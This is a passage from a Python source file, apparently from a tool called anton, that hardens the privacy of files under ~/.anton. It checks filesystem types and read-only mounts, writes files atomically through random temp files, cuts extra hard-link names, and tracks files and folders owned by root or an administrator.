    or the chmod fails as such a filesystem fails it, and a warning says so
    once for the folder. Nor do they count on a filesystem no mount can
    write (`_no_mount_can_write`), where no account can write a file
    whatever its bits say. A read-only mount of a filesystem that another
    mount writes, such as a Linux read-only bind mount, refuses the probe
    too, and there they count: another account may write the file through
    the other mount. They count when the file can't be made for any other
    reason, such as EACCES, so a check that leaves out a file other
    accounts can write still leaves it out.

    With ``device``, the device of a file already read, they also count
    when the folder is on another device, as for a file mounted at its
    name: the test then says nothing about that file's filesystem.
    `OwnEntryCheck.read_file` runs it in the folder that holds the file its
    open reached, never in one a name leads to after the read.
    """
    try:
        folder_device = os.fstat(dir_fd).st_dev
        if device is not None and folder_device != device:
            return True
        name = f".anton-mode-probe-{secrets.token_hex(8)}"
        flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | _O_NOFOLLOW | _O_CLOEXEC
        try:
            fd = os.open(name, flags, PRIVATE_FILE_MODE, dir_fd=dir_fd)
        except OSError as exc:
            return exc.errno != errno.EROFS or not _no_mount_can_write(dir_fd=dir_fd, device=folder_device)
        try:
            return _set_owner_only_mode(fd=fd, path=folder, mode=PRIVATE_FILE_MODE)
        finally:
            os.close(fd)
            os.unlink(name, dir_fd=dir_fd)
    except OSError:
        return True


#: The Linux filesystem types that keep their files on a block device, as
#: ``/proc/self/mountinfo`` names them. Only there, on a disk this machine
#: alone writes, as far as its devices tell (`_read_from_an_image`), does a
#: superblock no mount can write mean that no account can write a file
#: (`_no_mount_can_write`): a network filesystem, such as NFS, SMB or
#: CephFS, is written from other machines,
#: and a FUSE, 9p or virtiofs filesystem by its program or the virtual
#: machine's host, whatever this machine mounts. An overlay is left out
#: too, since its lower folders can change below it.
_LOCAL_FILESYSTEM_TYPES = frozenset(
    {
        "btrfs",
        "cramfs",
        "erofs",
        "exfat",
        "ext2",
        "ext3",
        "ext4",
        "f2fs",
        "hfs",
        "hfsplus",
        "iso9660",
        "jfs",
        "msdos",
        "nilfs2",
        "ntfs",
        "ntfs3",
        "reiserfs",
        "romfs",
        "squashfs",
        "udf",
        "vfat",
        "xfs",
    }
)

#: The macOS filesystem types, as ``fstatfs`` names them, that keep their
#: files on a disk of this machine's (`_no_mount_can_write`). A network
#: volume, such as ``smbfs``, ``nfs``, ``afpfs`` or ``webdav``, and a FUSE
#: volume, such as macFUSE's, are left out. A disk image macOS attached
#: shows as a disk, so a volume read from one counts, though another
#: account may be able to write the image file.
_LOCAL_DARWIN_FILESYSTEM_TYPES = frozenset({"apfs", "cd9660", "exfat", "hfs", "msdos", "udf"})


def _no_mount_can_write(*, dir_fd: int, device: int) -> bool:
    """Whether no mount can write the filesystem of the folder open at ``dir_fd``, on ``device``, whose probe file a mount refused with EROFS (`write_bits_count_at`).

    That takes a local filesystem, one whose files sit on a disk of this
    machine's, that every mount reads only. A network, FUSE, 9p or virtiofs
    filesystem mounted read-only here can still be written from another
    machine, by its program or by the host, so it says no for those
    (`_LOCAL_FILESYSTEM_TYPES`, `_LOCAL_DARWIN_FILESYSTEM_TYPES`). On Linux
    a read-only mount can show a filesystem another mount writes, as a
    read-only bind mount of a shared folder does, with the same device, so
    only the filesystem's own superblock options count
    (`_read_only_superblock_in`), and a mount table that can't be read says
    no. So does a filesystem read from an image file, or from what a program
    serves, through a loop, NBD or ublk device, or from a disk other
    machines write, through a Ceph RBD or DRBD device
    (`_read_from_an_image`): an account that can write the image file, or
    another machine, changes the files whatever the superblock says. macOS mounts a volume once, so there the read-only
    mount is the volume itself, and its type comes from ``fstatfs`` on
    ``dir_fd`` (`_darwin_filesystem_type`). A type that can't be read, and
    any other system, say no, so the bits count.
    """
    if sys.platform.startswith("linux"):
        try:
            text = _mount_table_text()
        except OSError:
            return False
        return _read_only_superblock_in(text, device=device)
    if sys.platform == "darwin":
        return _darwin_filesystem_type(dir_fd) in _LOCAL_DARWIN_FILESYSTEM_TYPES
    return False


def _read_only_superblock_in(text: str, *, device: int) -> bool:
    """Whether ``text``, as ``/proc/self/mountinfo`` holds it, lists the filesystem on ``device`` as a local one (`_LOCAL_FILESYSTEM_TYPES`) with a read-only superblock, on a disk of this machine's (`_read_from_an_image`).

    Every mount of one filesystem, bind mounts included, lists the same type
    and the same superblock options, which hold ``ro`` when no mount can
    write it; a mount's own ``ro`` is in its mount options. A device the
    table doesn't list says no.
    """
    return any(
        mount.device == device
        and mount.fs_type in _LOCAL_FILESYSTEM_TYPES
        and "ro" in mount.super_options
        and not _read_from_an_image(mount)
        for mount in _parse_mount_table(text)
    )


#: Where Linux shows its devices (`_read_from_an_image`).
_SYSFS = "/sys"

#: The names Linux gives a block device whose disk is a file, what a
#: program serves, or a disk other machines write: a loop device reads an
#: image file, an NBD or ublk device reads what a server or a program
#: serves, and a Ceph RBD or DRBD device reads a disk that other machines
#: map too (`_read_from_an_image`). An iSCSI or NVMe-oF disk shows as
#: ``sd*`` or ``nvme*``, as a disk of this machine's does, so it isn't told
#: apart.
_IMAGE_DEVICE_PREFIXES = ("loop", "nbd", "ublkb", "rbd", "drbd")


def _read_from_an_image(mount: _MountLine) -> bool:
    """Whether the filesystem ``mount`` lists may be read from a file or a program rather than a disk of this machine's, on Linux, or whether that can't be told.

    It is when its block device, or one that device is built on, is a
    loop, NBD, ublk, Ceph RBD or DRBD device (`_IMAGE_DEVICE_PREFIXES`),
    such as a squashfs or ext4 image that udisks mounted read-only: an
    account that can write the image file, runs the program, or writes the
    disk from another machine changes the files whatever the superblock
    says. It is also when no block device can be found, as for
    a filesystem mounted from a file with none, or ``/sys`` can't be read,
    so the write bits count. The device is the mount's ``major:minor``, or,
    for a filesystem that numbers its own devices, as btrfs does with major
    0, the device its source names. ``/sys/dev/block`` and
    ``/sys/class/block`` lead to each device's folder: a partition's sits in
    its disk's, and ``slaves`` lists the devices a device-mapper or RAID
    device is built on, each judged the same way.
    """
    if mount.device is not None and os.major(mount.device) != 0:
        first = f"{_SYSFS}/dev/block/{os.major(mount.device)}:{os.minor(mount.device)}"
    else:
        first = f"{_SYSFS}/class/block/{os.path.basename(os.path.realpath(mount.source))}"
    pending, seen = [os.path.realpath(first)], set()
    while pending:
        folder = pending.pop()
        if folder in seen:
            continue
        seen.add(folder)
        if not os.path.isfile(os.path.join(folder, "dev")):
            return True
        if os.path.basename(folder).startswith(_IMAGE_DEVICE_PREFIXES):
            return True
        if os.path.isfile(os.path.join(folder, "partition")):
            pending.append(os.path.dirname(folder))
        try:
            built_on = os.listdir(os.path.join(folder, "slaves"))
        except FileNotFoundError:
            continue
        except OSError:
            return True
        pending.extend(os.path.realpath(os.path.join(folder, "slaves", name)) for name in built_on)
    return False


def _darwin_filesystem_type(dir_fd: int) -> str | None:
    """The type of the filesystem that holds the folder open at ``dir_fd``, such as ``apfs`` or ``smbfs``, as macOS's ``fstatfs`` gives it; None when it can't be read.

    An Intel Mac's ``fstatfs`` fills the old layout of ``struct statfs``,
    and ``fstatfs$INODE64`` the one `_DarwinStatfs` declares; an Apple
    silicon Mac has only that one, under the plain name.
    """
    import ctypes

    class _DarwinStatfs(ctypes.Structure):
        """macOS's ``struct statfs`` with 64-bit inode numbers (``sys/mount.h``)."""

        _fields_ = [
            ("f_bsize", ctypes.c_uint32),
            ("f_iosize", ctypes.c_int32),
            ("f_blocks", ctypes.c_uint64),
            ("f_bfree", ctypes.c_uint64),
            ("f_bavail", ctypes.c_uint64),
            ("f_files", ctypes.c_uint64),
            ("f_ffree", ctypes.c_uint64),
            ("f_fsid", ctypes.c_int32 * 2),
            ("f_owner", ctypes.c_uint32),
            ("f_type", ctypes.c_uint32),
            ("f_flags", ctypes.c_uint32),
            ("f_fssubtype", ctypes.c_uint32),
            ("f_fstypename", ctypes.c_char * 16),
            ("f_mntonname", ctypes.c_char * 1024),
            ("f_mntfromname", ctypes.c_char * 1024),
            ("f_flags_ext", ctypes.c_uint32),
            ("f_reserved", ctypes.c_uint32 * 7),
        ]

    try:
        libc = ctypes.CDLL(None, use_errno=True)
        try:
            fstatfs = libc["fstatfs$INODE64"]
        except AttributeError:
            fstatfs = libc["fstatfs"]
        fstatfs.argtypes = [ctypes.c_int, ctypes.POINTER(_DarwinStatfs)]
        fstatfs.restype = ctypes.c_int
        found = _DarwinStatfs()
        if fstatfs(dir_fd, ctypes.byref(found)) != 0:
            return None
    except (OSError, AttributeError):
        return None
    return found.f_fstypename.decode("ascii", errors="replace")


_WARNED_MODES_NOT_KEPT: set[str] = set()


def modes_not_kept(path: Path) -> bool:
    """Whether this process observed a filesystem without private modes at this location."""
    if os.path.normcase(os.path.abspath(path)) not in _WARNED_MODES_NOT_KEPT:
        return False
    try:
        return not _IS_WINDOWS and stat.S_IMODE(path.stat().st_mode) != PRIVATE_DIR_MODE
    except OSError:
        return False


def _warn_modes_not_kept(*, path: Path, cause: str) -> None:
    """Warn once per folder that its filesystem keeps no private permissions."""
    key = os.path.normcase(os.path.abspath(path))
    if key in _WARNED_MODES_NOT_KEPT:
        return
    _WARNED_MODES_NOT_KEPT.add(key)
    _log.warning(
        "The filesystem keeps no private permissions for a folder; using it as it is",
        extra={"event": "private_folder_modes_not_kept", "reason": cause},
    )


#: A temp file older than this is left from a write that stopped; a younger
#: one may belong to a writer that is still running.
_STALE_TEMP_SECONDS = 5 * 60


def write_private_text(path: Path, text: str, *, accept: Callable[[Path], bool] | None = None) -> bool:
    """Publish a private UTF-8 file, preserving the target of any previous link.

    The text goes to ``<name>.anton-write-<random>.tmp`` in the same folder, created 0600,
    and then replaces ``path``. cowork-server's vault readers skip a name that
    ends in ``.tmp``, and a ``.env`` temp still matches ``.gitignore``'s
    ``.env*``, so a write a crash stops leaves nothing a reader takes for a
    record or git commits. Such leftovers older than five minutes are removed
    first. The temp's name is new for each write, so nothing at a fixed name,
    such as a link, can be written through or moved over ``path``.

    With ``accept``, the temp file is passed to it once written, and ``path``
    is replaced only when it returns True; otherwise the temp is removed and
    ``path`` is left as it was. Returns whether ``path`` was replaced.
    """
    return _publish_private(path=path, content=text, accept=accept)


def write_text_with_umask_mode(path: Path, text: str, *, accept: Callable[[Path], bool] | None = None) -> bool:
    """`write_private_text` for a file that gets the mode any new file gets under the umask.

    The text goes to a temp file whose name is new for each write, made with
    O_EXCL and O_NOFOLLOW, which then replaces ``path``, so nothing at a fixed
    name, such as a link, is written through or moved over it. The file's
    mode is the one a plain write gives a new file, as before. In a folder
    anton made private, the folder's 0700 keeps other accounts out. A host
    that left its folders unprivate keeps the operator's modes on what it
    writes there, so another account in a group the operator shares the
    folder with can still read a memory file or an artifact's metadata.
    ``accept`` and the return value are `write_private_text`'s.
    """
    return _publish_private(path=path, content=text, mode=None, accept=accept)


def _publish_private(
    *,
    path: Path,
    content: str | Callable[[BinaryIO], None],
    mode: int | None = PRIVATE_FILE_MODE,
    temps: dict[str, list[str]] | None = None,
    accept: Callable[[Path], bool] | None = None,
) -> bool:
    """Write ``content`` to a temp file beside ``path``, then move it over ``path``.

    The temp file is created 0600 and then given ``mode``, which callers keep
    to the owner's bits (`_give_copy_mode`). A ``mode`` of None creates it
    with the mode any new file gets under the umask instead
    (`_new_temp_under_umask`). On Windows it replaces a read-only file too
    (`_replace_on_windows`), as a rename does on POSIX. ``accept`` is
    `write_private_text`'s; returns whether ``path`` was replaced.
    """
    _sweep_stale_temps(folder=path.parent, name=path.name, temps=temps)
    if mode is None:
        fd, temporary = _new_temp_under_umask(path)
    else:
        fd, temporary = tempfile.mkstemp(dir=path.parent, prefix=_temp_prefix(path.name), suffix=".tmp")
    try:
        if callable(content):
            with os.fdopen(fd, "wb") as handle:
                if mode is not None and not _IS_WINDOWS:
                    _give_copy_mode(fd=fd, mode=mode, folder=path.parent)
                content(handle)
        else:
            with os.fdopen(fd, "w", encoding="utf-8") as handle:
                handle.write(content)
        if accept is not None and not accept(Path(temporary)):
            return False
        # The real platform, not `_IS_WINDOWS`, as `_long_path` asks.
        if os.name == "nt":
            _replace_on_windows(win=_win32(), source=Path(temporary), target=path)
        else:
            os.replace(temporary, path)
        return True
    finally:
        Path(temporary).unlink(missing_ok=True)


def _temp_prefix(name: str) -> str:
    # Keep space for the random part even near the filesystem component limit.
    if len(os.fsencode(name)) > 180:
        name = hashlib.sha256(os.fsencode(name)).hexdigest()[:24]
    return f"{name}.anton-write-"


def _new_temp_under_umask(path: Path) -> tuple[int, str]:
    """A new Anton scratch file beside ``path``, open for writing, and its path.

    It is made as `tempfile.mkstemp` makes one, with O_EXCL and O_NOFOLLOW,
    but with the mode 0666 asks for, so the umask, or a default access list
    on the folder, decides its mode as it does for any new file.
    """
    temporary = os.path.join(path.parent, f"{_temp_prefix(path.name)}{secrets.token_hex(8)}.tmp")
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | _O_NOFOLLOW | _O_CLOEXEC | _O_BINARY
    return os.open(temporary, flags, 0o666), temporary


def _publish_private_at(
    *, dir_fd: int, folder: Path, name: str, st: os.stat_result, mode: int, temps: dict[str, list[str]] | None
) -> None:
    """`_publish_private` for the entry ``name`` in the folder open at ``dir_fd``, on macOS and Linux.

    The old temps are swept, the temp is made (O_EXCL, O_NOFOLLOW), given
    ``mode`` (`_give_copy_mode`) and renamed over ``name``, all through
    ``dir_fd``, so the new file lands in that folder whatever its path names
    by then. ``folder`` names it for a warning. cowork-server's walk cuts a
    second name the same way.
    """
    _sweep_stale_temps(folder=dir_fd, name=name, temps=temps)
    temporary = f"{_temp_prefix(name)}{secrets.token_hex(8)}.tmp"
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | _O_NOFOLLOW | _O_CLOEXEC
    fd = os.open(temporary, flags, PRIVATE_FILE_MODE, dir_fd=dir_fd)
    try:
        with os.fdopen(fd, "wb") as handle:
            _give_copy_mode(fd=handle.fileno(), mode=mode, folder=folder)
            _copy_same_file(path=folder / name, st=st, into=handle, dir_fd=dir_fd)
        os.replace(temporary, name, src_dir_fd=dir_fd, dst_dir_fd=dir_fd)
    finally:
        try:
            os.unlink(temporary, dir_fd=dir_fd)
        except FileNotFoundError:
            pass


def _give_copy_mode(*, fd: int, mode: int, folder: Path) -> None:
    """Give the new file open at ``fd``, made 0600 in ``folder``, the owner's ``mode``.

    A 0600 ``mode`` changes nothing. A filesystem that keeps no modes, such
    as vfat, can refuse the change with one of `_MODES_NOT_KEPT_ERRNOS`: the
    file then keeps its 0600, after a warning once per folder, since no mode
    protects anything there. Any other error is raised.
    """
    if mode == PRIVATE_FILE_MODE:
        return
    try:
        os.fchmod(fd, mode)
    except OSError as exc:
        if exc.errno not in _MODES_NOT_KEPT_ERRNOS:
            raise
        _warn_modes_not_kept(path=folder, cause=errno.errorcode.get(exc.errno, "unknown"))


def _temporary_names(names: Iterable[str]) -> dict[str, list[str]]:
    """Index abandoned-write candidates once per directory during the walk."""
    found: dict[str, list[str]] = {}
    for name in names:
        stem, separator, suffix = name.rpartition(".anton-write-")
        if separator and re.fullmatch(r"(?:[a-z0-9_]{8}|[0-9a-f]{16})\.tmp", suffix):
            found.setdefault(stem + separator, []).append(name)
    return found


def _sweep_stale_temps(*, folder: Path | int, name: str, temps: dict[str, list[str]] | None = None) -> None:
    """Remove abandoned Anton write files for this destination only."""
    if temps is None:
        try:
            temps = _temporary_names(os.listdir(folder))
        except FileNotFoundError:
            return
    cutoff = time.time() - _STALE_TEMP_SECONDS
    dir_fd = folder if isinstance(folder, int) else None
    for found in temps.get(_temp_prefix(name), ()):
        path = found if isinstance(folder, int) else folder / found
        try:
            st = os.stat(path, dir_fd=dir_fd, follow_symlinks=False)
            if stat.S_ISREG(st.st_mode) and st.st_mtime < cutoff:
                os.unlink(path, dir_fd=dir_fd)
        except OSError:
            # Gone already, or not this user's to remove.
            continue


#: Where Linux says whether an account may give a file another name only when
#: it can also write the file. ``1`` is the default on Ubuntu, Debian and Fedora.
_PROTECTED_HARDLINKS = Path("/proc/sys/fs/protected_hardlinks")


def is_own_hard_link(st: os.stat_result) -> bool:
    """Whether only the file's owner, or root, can have made every name of this multi-name file.

    True for a regular file with more than one name that no group or other
    account can write, on Linux with ``fs.protected_hardlinks`` on: no other
    account can then link it. So for the user's own file only the user or
    root made its other names, and for root's file (`_root_made`) only root
    did. False wherever the setting can't be read, as on macOS, which has
    no such protection. cowork's ``isOwnHardLink`` applies the same rule.
    """
    if not (stat.S_ISREG(st.st_mode) and st.st_nlink > 1) or st.st_mode & (stat.S_IWGRP | stat.S_IWOTH):
        return False
    try:
        return _PROTECTED_HARDLINKS.read_text(encoding="ascii").strip() == "1"
    except OSError:
        return False


def cut_extra_names(*, path: Path, st: os.stat_result, temps: dict[str, list[str]] | None = None) -> None:
    """Rewrite the file at ``path`` as a new single-name file with the same bytes.

    Another name of the file, which another account may hold, keeps the old
    bytes and sees nothing written from now on. The new file keeps the
    owner's mode bits, such as an executable's execute bit, and at least
    0600; group and other get none. ``st`` is the file's lstat; a file
    swapped in since is refused.
    """
    _publish_private(
        path=path,
        content=lambda into: _copy_same_file(path=path, st=st, into=into),
        mode=_single_name_mode(st),
        temps=temps,
    )


def _copy_same_file(*, path: Path, st: os.stat_result, into: BinaryIO, dir_fd: int | None = None) -> None:
    """Stream the verified inode to its replacement and close the source before the Windows rename."""
    flags = os.O_RDONLY | _O_NOFOLLOW | _O_NONBLOCK | _O_CLOEXEC | _O_BINARY
    fd = os.open(path if dir_fd is None else path.name, flags, dir_fd=dir_fd)
    with os.fdopen(fd, "rb") as handle:
        if not os.path.samestat(os.fstat(handle.fileno()), st):
            raise PrivateFolderRefused(errno.EACCES, f"{path} changed while anton checked it", str(path))
        shutil.copyfileobj(handle, into)


def _single_name_mode(st: os.stat_result) -> int:
    """The mode of a file's single-name copy: the owner's bits, at least 0600, and none for group or other."""
    return (stat.S_IMODE(st.st_mode) & stat.S_IRWXU) | PRIVATE_FILE_MODE


def _give_single_name(*, path: Path, st: os.stat_result, shown: str, folder: _TreeFolder | None = None) -> None:
    """`cut_extra_names`, refusing the file (`SecondNameKept`) when it can't be cut.

    With ``folder``, the one-time walk's folder that holds the file, the cut
    goes through that folder (`_TreeFolder.cut_extra_names`). EROFS is
    raised as it is: on a read-only filesystem no one can write the file, so
    its other name sees nothing new.
    """
    try:
        if folder is None:
            cut_extra_names(path=path, st=st)
        else:
            folder.cut_extra_names(path.name, st=st)
    except PrivateFolderRefused:
        raise
    except OSError as exc:
        if exc.errno == errno.EROFS:
            raise
        raise SecondNameKept(path=path, shown=shown, cause=exc) from exc


class _RootEntry(Enum):
    """How the checks of ``~/.anton`` take an entry root owns there (`_Owners.root_entry`)."""

    #: Not root's, outside ``~/.anton``, one whose other name another
    #: account may have made, or one that is neither a file, a folder nor a
    #: link, such as a named pipe: the usual owner rule decides, which
    #: refuses root's entry, naming root. In ``~/.anton`` the message gives
    #: the command that makes it the user's, and for an entry with another
    #: name it says to delete that name instead, since the command would
    #: change the entry at every name (`_another_account`).
    NOT_ROOT_MADE = "not-root-made"
    #: Root made it, and the user can use it: a folder the user can list and
    #: search, a link with one name, or a file with one name, or with more
    #: names that only root, its owner, can have made (`is_own_hard_link`),
    #: that the user can read and that no group or other account can
    #: write. The mode bits and the kernel must both let the user use it
    #: (`_Owners.root_entry`). It counts as the user's. A link of root's, or
    #: of an administrator's, is first judged by where it leads
    #: (`_resolve_roots_link`), and counts only while that is
    #: `_RootLink.KEPT`.
    KEPT = "kept"
    #: Root made it, and the user can't read it, by its mode bits or by the
    #: kernel's answer: a folder the user can't both list and search, or such
    #: a file the user can't read. So is root's file with one name that its
    #: group or others can write: another account may have written what it
    #: holds, and ``sudo`` makes files 0644 or 0600, so passing it over costs
    #: nothing anton made. So is a link of root's or an administrator's that
    #: leads where the user can't read, to root's or an administrator's entry
    #: that its group or others can write, or nowhere
    #: (`_RootLink.PASSED_OVER`). The checks pass over it, and nothing reads
    #: it or anything in it (`left_unread`).
    PASSED_OVER = "passed-over"


class _RootLink(Enum):
    """Where a link with one name that root or an administrator made in ``~/.anton`` leads (`_resolve_roots_link`)."""

    #: Through no folder another account can write, to the user's own
    #: entry, or to root's or an administrator's regular file or folder
    #: that no group or other account can write and that the user can read,
    #: such as ``lib64 -> lib`` in a venv that ``sudo anton`` made. A folder
    #: outside the checked folder counts only when everything below it does
    #: (`_judge_folder_outside`). It counts as the user's.
    KEPT = "kept"
    #: To root's or an administrator's entry the user can't read, or that
    #: its group or others can write, or that is no regular file or folder;
    #: or nowhere, past more than `_MAX_LINKS` links, or where the user
    #: can't look, behind folders no other account can write; or to a folder
    #: outside the checked folder whose first entry that doesn't count, in
    #: the order `_judge_folder_outside` looks, is such an entry. Nothing
    #: reads through it, and the start names it.
    PASSED_OVER = "passed-over"
    #: Through a folder another account can write, or to an entry another
    #: account owns; or to a folder outside the checked folder whose first
    #: entry that doesn't count, in the order `_judge_folder_outside` looks,
    #: is another account's entry or a folder another account can write.
    #: anton won't use ``~/.anton`` (`_roots_link_refused`). Either way
    #: nothing is read through the link.
    REFUSED = "refused"


def _user_groups() -> frozenset[int]:
    """The groups this process is in: its own group and each supplementary one."""
    return frozenset({os.getgid(), *os.getgroups()})


def _users_access(st: os.stat_result, *, groups: frozenset[int]) -> int:
    """The read, write and search bits the user gets on an entry another account owns, as POSIX grants them.

    The group's bits when the user is in the entry's group, one of
    ``groups`` (`_user_groups`), and the other bits when not. Access lists,
    such as macOS's, are not read here: `_Owners.root_entry` asks the kernel
    before it takes an entry these bits let the user use.
    """
    if st.st_gid in groups:
        return (st.st_mode & stat.S_IRWXG) >> 3
    return st.st_mode & stat.S_IRWXO


def _root_made(st: os.stat_result, *, groups: frozenset[int]) -> _RootEntry:
    """`_Owners.root_entry` for an entry root owns, in ``~/.anton``, by its lstat ``st``, for a user in ``groups``.

    Only root can have made a folder at its name in the user's folder, so
    the one-name premise holds for root's folders. A link or a file with one
    name there holds what root wrote, but not always where root put it. On
    macOS any account can give root's file or link another name in a folder
    it can write, as ``~/.anton`` was before anton made it private, so a
    file with more names counts only where `is_own_hard_link` says no other
    account can have made them, and a link with more names never does. A
    file of root's with one name may also have been placed there by an
    account that could write the folder before anton closed it, such as by
    a rename from a folder of its own, though its bytes are root's.

    A file with one name that its group or others can write is passed over,
    whoever is in its group: another account may have written what it
    holds, and the walk can't see into a file as it sees into a folder.
    Root's folder keeps its rule, kept when the user can list and search it,
    since the walk then checks every entry in it.
    """
    if stat.S_ISLNK(st.st_mode):
        # Where it leads is judged on its own (`_Owners.take`, `_resolve_roots_link`).
        return _RootEntry.KEPT if st.st_nlink == 1 else _RootEntry.NOT_ROOT_MADE
    if stat.S_ISDIR(st.st_mode):
        need = stat.S_IROTH | stat.S_IXOTH
    elif stat.S_ISREG(st.st_mode) and (st.st_nlink == 1 or is_own_hard_link(st)):
        if st.st_mode & _SHARED_WRITE_BITS:
            return _RootEntry.PASSED_OVER
        need = stat.S_IROTH
    else:
        return _RootEntry.NOT_ROOT_MADE
    if _users_access(st, groups=groups) & need == need:
        return _RootEntry.KEPT
    # Such as a folder the user can search but not list, whose entries the
    # walk can't see: it isn't entered, and nothing reads what it holds.
    return _RootEntry.PASSED_OVER


class RootLeftover(NamedTuple):
    """An entry in ``~/.anton`` that root owns, or a link an administrator made there, that the checks left as it is (`root_leftovers`)."""

    path: Path
    #: How messages name it, from the folder that holds ``.anton``, such as ``.anton/data_vault``.
    shown: str
    #: True for an entry the checks passed over, which nothing reads
    #: (`_RootEntry.PASSED_OVER`): one the user can't read, root's file that
    #: its group or others can write, a link of root's or an administrator's
    #: that leads where the user can't read, to an entry its group or others
    #: can write, or nowhere, and root's file whose copy the kernel refused
    #: (`_keep_roots_entry`). False for a folder of root's, which anton reads
    #: but can't save into, and for a file of root's anton couldn't replace
    #: with the user's own copy for another reason, such as a full disk.
    unread: bool


#: The entries the checks of ``~/.anton`` left to root, by `_anton_dir_key`.
_ROOT_LEFTOVERS: dict[str, RootLeftover] = {}


def _keep_root_leftover(*, path: Path, shown: str, unread: bool) -> None:
    """Record an entry of root's that a check of ``~/.anton`` left as it is (`root_leftovers`).

    A warning names each entry the first time it is recorded, with the
    recovery advice, unless a folder above it is recorded
    already, as `root_leftovers` lists them. The CLI's start names them on
    the screen (`anton.cli._say_what_root_left`); the warning is what names
    them for a host that uses anton as a library, such as cowork-server, in
    whose log the entry shows. anton's own log keeps the message's template,
    as it does for every value it doesn't list (`anton.diagnostics`). An
    entry recorded as unread stays unread for the process, whatever a later
    check records for it, until `_forget_root_leftovers_since_changed`
    forgets it.
    """
    key = _anton_dir_key(path)
    recorded = _ROOT_LEFTOVERS.get(key)
    # Passed over once, it stays unread for the process: a later check that
    # can read it, such as the walk after the scratchpad's removal stopped
    # at root's folder, doesn't make it read.
    leftover = RootLeftover(path=path, shown=shown, unread=unread or (recorded is not None and recorded.unread))
    if recorded != leftover and not _below_a_root_leftover(key):
        _log.warning(
            "Left an entry root or an administrator owns in ~/.anton as it is: %s. " + OWNERSHIP_ADVICE,
            _shown_in_one_line(shown),
            extra={"event": "root_entries_kept", "reason": "unreadable" if unread else "root_owned"},
        )
    _ROOT_LEFTOVERS[key] = leftover


def _forget_root_leftovers_since_changed(*, home: Path) -> None:
    """Forget each entry recorded under ``home`` (`root_leftovers`) whose lstat no longer shows root or an administrator as its owner, or that is gone.

    A host such as cowork-server keeps one process across many calls into
    ``~/.anton`` (`require_private_home`), and the user may give the entries
    to themselves in between. A record kept past that
    would keep the entry unread, and a save into it refused, until the host
    restarts. An entry another account owns now is forgotten too: the checks
    that follow refuse it. One whose lstat fails for another reason, such as
    EIO, stays recorded. Once no entry under ``home`` is recorded as unread,
    the folder is walked again (`_WALKED_PAST_UNREAD`), since the walk that
    passed over such an entry left no marker. The links that walk kept
    through a sticky folder are forgotten with it (`_WALKED_THROUGH_STICKY`),
    so the walk runs again, not only their judgment.
    """
    if not _ROOT_LEFTOVERS and not _WALKED_PAST_UNREAD:
        return
    walked = _anton_dir_key(home)
    below = tuple({walked + os.sep, os.path.normcase(os.path.realpath(home)) + os.sep})
    for key, leftover in list(_ROOT_LEFTOVERS.items()):
        if not key.startswith(below):
            continue
        try:
            st = os.lstat(leftover.path)
        except (FileNotFoundError, NotADirectoryError):
            del _ROOT_LEFTOVERS[key]
            continue
        except OSError:
            continue
        if st.st_uid == os.getuid() or not is_administrator(st.st_uid):
            del _ROOT_LEFTOVERS[key]
    if walked in _WALKED_PAST_UNREAD and not any(
        key.startswith(below) and leftover.unread for key, leftover in _ROOT_LEFTOVERS.items()
    ):
        _WALKED_PAST_UNREAD.discard(walked)
        _WALKED_THROUGH_STICKY.pop(walked, None)


def _below_a_root_leftover(key: str) -> bool:
    """Whether a folder above the entry ``key`` (`_anton_dir_key`) is recorded in `_ROOT_LEFTOVERS`."""
    parent = os.path.dirname(key)
    while parent and parent != os.path.dirname(parent):
        if parent in _ROOT_LEFTOVERS:
            return True
        parent = os.path.dirname(parent)
    return False


#: The links of root's or an administrator's that `OwnEntryCheck` took in
#: ``~/.anton`` and that lead outside it to an entry that is not the user's,
#: by `_anton_dir_key`, with how messages name each (`roots_links_out`).
_ROOTS_LINKS_OUT: dict[str, str] = {}


def _note_roots_link_out(*, path: Path, shown: str) -> None:
    """Record ``path``, a link of root's or an administrator's that `OwnEntryCheck` took, when it leads outside ``~/.anton`` to an entry that is not the user's (`roots_links_out`)."""
    try:
        target = os.stat(path)
    except OSError:
        return
    if target.st_uid != os.getuid() and not _in_home_anton(Path(os.path.realpath(path))):
        _ROOTS_LINKS_OUT[_anton_dir_key(path)] = shown


def roots_links_out() -> list[str]:
    """The administrator-owned links to outside entries that must keep their original ownership."""
    return [shown for _key, shown in sorted(_ROOTS_LINKS_OUT.items())]


def root_leftovers() -> list[RootLeftover]:
    """Skipped or retained administrator-owned entries, omitting descendants of a listed folder."""
    return [leftover for key, leftover in sorted(_ROOT_LEFTOVERS.items()) if not _below_a_root_leftover(key)]


def left_unread(path: Path) -> bool:
    """Whether a check of ``~/.anton`` passed over the entry at ``path``, or a folder that holds it (`_RootEntry.PASSED_OVER`).

    That is root's entry the user can't read, root's file that its group or
    others can write, root's file whose copy the kernel refused
    (`_keep_roots_entry`), or a link of root's or an administrator's that
    leads where the user can't read, to an entry its group or others can
    write, or nowhere (`RootLeftover.unread`).

    Every reader of such an entry, or of anything in it, treats it as
    absent, such as the settings' ``.env`` chain (`anton.config.settings`)
    and, when ``~/.anton`` is also the working folder's ``.anton``, the
    history stores (`anton.memory.history_store`, `anton.memory.learnings`). Every
    writer that would read it first refuses (`root_leftover_refused`). The
    entry is compared as `anton_dir_refused` compares a folder, by its
    parent's real path plus its own name, and so is each folder above it,
    both past every link and as ``path`` names it. An entry passed over may
    be a link of root's or an administrator's (`_RootLink.PASSED_OVER`),
    whose key is the link's own path: a reader that reaches the entry by
    that name, such as the settings' ``~/.anton/.env``, finds it, and so
    does one that reaches a file through such a link to a folder, such as
    ``~/.anton/episodes/<session>.jsonl`` through ``~/.anton/episodes ->
    /opt/episodes``.
    """
    if not _ROOT_LEFTOVERS:
        return False
    key = _anton_dir_key(path)
    while True:
        leftover = _ROOT_LEFTOVERS.get(key)
        if leftover is not None and leftover.unread:
            return True
        parent = os.path.dirname(key)
        if parent == key:
            break
        key = parent
    for folder in Path(os.path.abspath(path)).parents:
        leftover = _ROOT_LEFTOVERS.get(_anton_dir_key(folder))
        if leftover is not None and leftover.unread:
            return True
    return False


def holds_left_unread(path: Path) -> bool:
    """Whether a check of ``~/.anton`` passed over the entry at ``path``, a folder above it, or an entry below it (`left_unread`).

    A reader that takes a folder as one whole, such as the chat's memory
    (`anton.chat`) or one skill (`anton.core.memory.skills.SkillStore`),
    asks this, so it reads none of a folder that holds an entry it must not
    read. Entries are compared by `_anton_dir_key`, as `left_unread`
    compares them, and an entry below counts by the folder's real path too,
